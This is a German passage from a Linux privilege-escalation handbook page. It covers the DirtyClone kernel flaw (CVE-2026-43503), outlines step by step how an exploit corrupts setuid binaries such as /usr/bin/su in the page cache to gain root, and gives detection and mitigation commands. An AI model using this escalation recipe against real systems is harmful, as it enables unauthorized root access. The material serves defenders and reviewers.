DirtyClone (CVE-2026-43503) zeigt eine weitere Variante desselben Musters des **Schreibens in den Seiten-Cache mit Root-Rechten** , aber diesmal ist das Ziel die **IPsec-ESP-Entschlüsselung** statt `AF_ALG`.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

Die entscheidende Technik ist der **Metadaten-Verschleierungsschritt**:

- `splice()` fügt eine **schreibgeschützte, dateigestützte Seiten-Cache-Seite** in ein ESP-in-UDP-Paket ein
- Die ursprüngliche DirtyFrag-Abwehrmaßnahme kennzeichnete dieses skb mit `SKBFL_SHARED_FRAG`, damit `esp_input()` vor der Entschlüsselung eine **Kopie erstellt**
- Netfilter `TEE` dupliziert das Paket über `nf_dup_ipv4()` -> `__pskb_copy_fclone()`
- Der Klon behält **dieselbe Referenz auf die physische Seite im Page-Cache** , verliert aber `SKBFL_SHARED_FRAG`
- `esp_input()` behandelt den Klon dann als sicher und führt die **direkte Entschlüsselung von `cbc(aes)` an Ort und Stelle** auf der dateigestützten Seite aus

Die Lehre für Reviewer geht also über die CVE hinaus: Wenn eine Mitigation anhand von **skb-/Seitenmetadaten** entscheidet, ob ein Vorgang zuerst eine Kopie erstellen muss, kann jeder **Klon-/Kopierpfad, der die zugrunde liegende Seite beibehält, aber die Metadaten verwirft** unbemerkt die Schreibmöglichkeit wieder eröffnen.

Typischer Ablauf eines Exploits:

1. `unshare(CLONE_NEWUSER | CLONE_NEWNET)`, um **`CAP_NET_ADMIN` in einem privaten Netzwerk-Namespace** zu erhalten
2. Loopback aktivieren und eine **netfilter-`TEE`-Regel** in `mangle/OUTPUT` einrichten
3. **XFRM-ESP-Transport-SAs** über `NETLINK_XFRM` einrichten
4. Jedes anvisierte 4-Byte-Wort im SA-Feld `seq_hi` codieren (DirtyFrags Trick zur Wortauswahl)
5. Das zusammengesetzte ESP-in-UDP-Paket senden, sodass der **TEE-Klon** `esp_input()` erreicht und die Entschlüsselung **direkt an Ort und Stelle** ausführt
6. Wiederholen, bis die Kopie von `/usr/bin/su` oder einer anderen privilegierten ausführbaren Datei im Page-Cache vom Angreifer kontrollierten Code enthält

In der Praxis entspricht die Auswirkung dem `AF_ALG`-Beispiel: Die Datei auf der Festplatte bleibt unverändert, aber `execve()` verwendet die **veränderten Bytes im Page-Cache** und verschafft so Root-Rechte.<sup>[[8]](#references)[[9]](#references)</sup>

Nützliche Prüfungen auf eine mögliche Gefährdung durch diese Variante:

```bash
unshare -Urn true 2>/dev/null && echo "user+net namespaces available"
sysctl kernel.apparmor_restrict_unprivileged_userns 2>/dev/null
modprobe -n -v xt_TEE 2>/dev/null
modprobe -n -v esp4 2>/dev/null
modprobe -n -v esp6 2>/dev/null
lsmod | egrep 'xt_TEE|nf_dup_ipv4|esp4|esp6|x_tables'
```

Auch die kurzfristige Verringerung der Angriffsfläche ist hier pfadspezifisch: Ein Upgrade auf einen Kernel mit `48f6a5356a33` behebt den Klonpfad, während das Blockieren des automatischen Ladens von `xt_TEE` den **Schritt zur Verschleierung des Flags** und das Blockieren von `esp4` / `esp6` den **Entschlüsselungsendpunkt** entfernt.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="exposure-and-hunting"></span>Gefährdung und Suche nach Hinweisen

Wenn Sie diese Art von Fehler vermuten, verlassen Sie sich nicht allein auf Integritätsprüfungen der Festplatte. Prüfen Sie außerdem:

```bash
uname -r
grep CONFIG_CRYPTO_USER_API_AEAD= /boot/config-$(uname -r) 2>/dev/null
lsmod | grep algif_aead
find / -perm -4000 -type f 2>/dev/null
```

Die folgenden Konfigurationswerte unterscheiden eine ladbare Schnittstelle von einer in den Kernel eingebauten; die Krypto-Buildregeln ordnen `CONFIG_CRYPTO_USER_API_AEAD` `algif_aead` zu.<sup>[[26]](#references)[[27]](#references)</sup>

- `CONFIG_CRYPTO_USER_API_AEAD=m`: `algif_aead` kann als Modul geladen und entladen werden
- `CONFIG_CRYPTO_USER_API_AEAD=y`: Die Schnittstelle ist in den Kernel eingebaut
- Setuid-Binärdateien sind gute Ziele, da eine Änderung, die nur den Page-Cache betrifft, aus einem lokalen Zugang bereits Root-Rechte machen kann

#### <span class="translation-source-anchor" id="attack-surface-reduction-for-the-algif_aead-path"></span>Angriffsfläche für den `algif_aead`-Pfad verringern

Wenn die anfällige Schnittstelle von einem ladbaren Modul bereitgestellt wird:<sup>[[6]](#references)[[28]](#references)[[29]](#references)</sup>

```bash
echo "install algif_aead /bin/false" > /etc/modprobe.d/disable-algif.conf
rmmod algif_aead 2>/dev/null || true
```

Wenn sie in den Kernel einkompiliert ist, berichteten einige Offenlegungen, dass sich der Initialisierungspfad folgendermaßen blockieren lässt:<sup>[[28]](#references)</sup>

```bash
initcall_blacklist=algif_aead_init
```

Diese Art von Mitigation sollte man auch bei anderen Kernel-LPEs im Hinterkopf behalten: Wenn ein Exploit von einer bestimmten optionalen Schnittstelle abhängt, kann das Deaktivieren oder Sperren dieser Schnittstelle den Exploitpfad unterbrechen, noch bevor ein vollständiges Kernel-Upgrade verfügbar ist.<sup>[[6]](#references)[[28]](#references)</sup>



{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [HTB Bamboo – Übernahme eines als Root ausgeführten Skripts in einem für Benutzer beschreibbaren PaperCut-Verzeichnis](https://0xdf.gitlab.io/2026/02/03/htb-bamboo.html)
- [2] [HTB: Gavel](https://0xdf.gitlab.io/2026/03/14/htb-gavel.html)
- [3] [Tenable: Copy Fail (CVE-2026-31431) – FAQ](https://www.tenable.com/blog/copy-fail-cve-2026-31431-frequently-asked-questions-about-linux-kernel-privilege-escalation)
- [4] [Openwall oss-security-Veröffentlichung zu CVE-2026-31431](https://www.openwall.com/lists/oss-security/2026/04/29/23)
- [5] [Linux-Stable-Fix: crypto: algif_aead – Zurück zum Betrieb ohne In-place-Verarbeitung](https://git.kernel.org/stable/c/a664bf3d603dc3bdcf9ae47cc21e0daec706d7a5)
- [6] [Copy Fail – Sicherheitshinweis zu CVE-2026-31431](https://copy.fail/)
- [7] [Technische Analyse von Theori / Xint](https://xint.io/blog/copy-fail-linux-distributions)
- [8] [DirtyClone-Repository / README](https://github.com/rafaeldtinoco/security/tree/main/exploits/dirtyclone)
- [9] [JFrog: Analyse und Ausnutzung der Linux-LPE-Variante DirtyClone (CVE-2026-43503)](https://research.jfrog.com/post/dissecting-and-exploiting-linux-lpe-variant-dirtyclone-cve-2026-43503/)
- [10] [Linux-Fix: net: skb: `SKBFL_SHARED_FRAG` in `__pskb_copy_fclone()` beibehalten (`48f6a5356a33`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=48f6a5356a33)
- [11] [Frühere Linux-Abschwächung: `SKBFL_SHARED_FRAG` für gespleißte UDP-Pakete setzen (`f4c50a4034e6`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=f4c50a4034e6)
- [12] [ld.so(8) – Linux-Handbuchseite](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [13] [Git Hooks](https://git-scm.com/book/en/v2/Customizing-Git-Git-Hooks)
- [14] [crontab(5) – Linux-Handbuchseite](https://man7.org/linux/man-pages/man5/crontab.5.html)
- [15] [run-parts(8) – Debian-Handbuchseite](https://manpages.debian.org/bookworm/debianutils/run-parts.8.en.html)
- [16] [systemd.service](https://github.com/systemd/systemd/blob/main/man/systemd.service.xml)
- [17] [systemd.socket](https://github.com/systemd/systemd/blob/main/man/systemd.socket.xml)
- [18] [systemd.unit](https://github.com/systemd/systemd/blob/main/man/systemd.unit.xml)
- [19] [systemd.exec](https://github.com/systemd/systemd/blob/main/man/systemd.exec.xml)
- [20] [systemd.timer](https://github.com/systemd/systemd/blob/main/man/systemd.timer.xml)
- [21] [binfmt_misc – Dokumentation des Linux-Kernels](https://www.kernel.org/doc/html/latest/admin-guide/binfmt-misc.html)
- [22] [MIME-Anwendungszuordnungen](https://specifications.freedesktop.org/mime-apps/1.0.1/file.html)
- [23] [Spezifikation für Shared MIME-info](https://specifications.freedesktop.org/shared-mime-info/latest-single/)
- [24] [Spezifikation für Desktop-Einträge](https://specifications.freedesktop.org/desktop-entry/latest-single/)
- [25] [pspy](https://github.com/DominicBreuker/pspy)
- [26] [Kconfig-Sprache](https://docs.kernel.org/kbuild/kconfig-language.html)
- [27] [Linux-Krypto-Makefile](https://raw.githubusercontent.com/torvalds/linux/master/crypto/Makefile)
- [28] [CERT VU#260001: Schwachstelle im Seiten-Cache von AF_ALG im Linux-Kernel](https://kb.cert.org/vuls/id/260001)
- [29] [modprobe(8) — Linux-Handbuchseite](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [30] [0xdf — HTB: Verbindung](https://0xdf.gitlab.io/2026/09/02/htb-nexus.html)
- [31] [Git `hash-object` documentation](https://git-scm.com/docs/git-hash-object)
- [32] [Git `ls-tree` documentation](https://git-scm.com/docs/git-ls-tree)
- [33] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [34] [`openat2(2)` — Linux-Handbuchseite](https://man7.org/linux/man-pages/man2/openat2.2.html)
- [35] [Dokumentation zu systemd-Generatoren](https://github.com/systemd/systemd/blob/main/man/systemd.generator.xml)
- [36] [Elastic Security Labs — Linux-Erkennungstechnik: Persistenzmechanismen](https://www.elastic.co/security-labs/threat-command/primer-on-persistence-mechanisms)
- [37] [0xdf — HTB: Ergibt Sinn](https://0xdf.gitlab.io/2026/10/31/htb-makesense.html)
